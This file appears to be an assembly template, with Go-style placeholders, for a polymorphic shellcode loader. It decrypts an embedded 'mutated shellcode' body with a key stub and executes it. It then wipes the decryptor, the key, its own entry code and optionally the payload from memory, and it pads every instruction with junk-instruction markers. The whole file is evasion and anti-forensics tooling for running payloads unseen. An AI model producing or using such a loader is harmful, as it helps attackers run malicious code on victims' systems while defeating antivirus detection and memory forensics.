.code64

// iji means insert junk instruction
// ijs means insert junk instruction with short version

entry:
  // save context and prepare the environment
  {{db .SaveContext}}
  push rbx                                     {{ijs}}

  // calculate the entry address
  lea rbx, [rip + entry]                       {{ijs}}

  // save arguments for call shellcode
  push rcx                                     {{ijs}}
  push rdx                                     {{ijs}}
  push r8                                      {{ijs}}
  push r9                                      {{ijs}}

  // execute core steps
  call recover_shellcode                       {{ijs}}
  call erase_mutator_stub                      {{ijs}}
  call erase_key_stub                          {{ijs}}

  // erase useless functions and part of entry
 flag_eraser_1:
  lea rcx, [rbx + recover_shellcode]           {{iji}}
  mov rdx, eraser_stub - recover_shellcode     {{iji}}
  call eraser_stub                             {{iji}}
  mov rcx, rbx                                 {{iji}}
  mov rdx, flag_eraser_1                       {{iji}}
  call eraser_stub                             {{iji}}

  // restore arguments for call shellcode
  pop r9                                       {{ijs}}
  pop r8                                       {{ijs}}
  pop rdx                                      {{ijs}}
  pop rcx                                      {{ijs}}

  // ensure stack is 16 bytes aligned
  push rbp                                     {{iji}}
  mov rbp, rsp                                 {{iji}}
  and rsp, 0xFFFFFFFFFFFFFFF0                  {{iji}}

  // call the shellcode
  sub rsp, 0x80                                {{iji}}
  call body                                    {{iji}}
  add rsp, 0x80                                {{iji}}

  // restore stack and rbp
  mov rsp, rbp                                 {{iji}}
  pop rbp                                      {{iji}}

  // save the shellcode return value
  push rax                                     {{iji}}

  // erase the shellcode stub
{{if .EraseBody}}
  lea rcx, [rbx + body]              {{iji}}
  mov rdx, {{hex .BodySize}}         {{iji}}
  call eraser_stub                   {{iji}}
{{end}}

  // erase the above instructions
 flag_eraser_2:
  mov rcx, rbx                       {{iji}}
  // prevent appear three 0x00
  xor edx, edx                       {{iji}}
  add dx, flag_eraser_2 + 8          {{iji}}
  call eraser_stub                   {{iji}}

  // erase the eraser stub
  lea rdi, [rbx + eraser_stub]       {{iji}}
  lea rsi, [rbx + key_stub]          {{iji}}
  // prevent appear three 0x00
  xor ecx, ecx                       {{iji}}
  add cx, {{hex .EraserSize}}        {{iji}}
  cld                                {{iji}}
  rep movsb                          {{iji}}

  // restore the shellcode return value
  pop rax                            {{iji}}

  // restore context
  pop rbx                            {{iji}}
  {{db .RestoreContext}}
  ret                                {{iji}}

recover_shellcode:
  lea rcx, [rbx + body]                        {{iji}}
  mov rdx, {{hex .BodySize}}                   {{iji}}
  lea r8,  [rbx + key_stub]                    {{iji}}
  mov r9,  {{hex .KeySize}}                    {{iji}}
  sub rsp, 0x40                                {{iji}}
  call mutator_stub                            {{iji}}
  add rsp, 0x40                                {{iji}}
  ret                                          {{iji}}

erase_mutator_stub:
  lea rcx, [rbx + mutator_stub]                {{iji}}
  mov rdx, {{hex .MutatorSize}}                {{iji}}
  call eraser_stub                             {{iji}}
  ret                                          {{iji}}

erase_key_stub:
  lea rcx, [rbx + key_stub]                    {{iji}}
  mov rdx, {{hex .KeySize}}                    {{iji}}
  call eraser_stub                             {{iji}}
  ret                                          {{iji}}

mutator_stub:
  {{db .MutatorStub}}                          {{iji}}

eraser_stub:
  {{db .EraserStub}}                           {{iji}}

key_stub:
  {{db .KeyStub}}                              {{iji}}

body:
  // mutated shellcode data
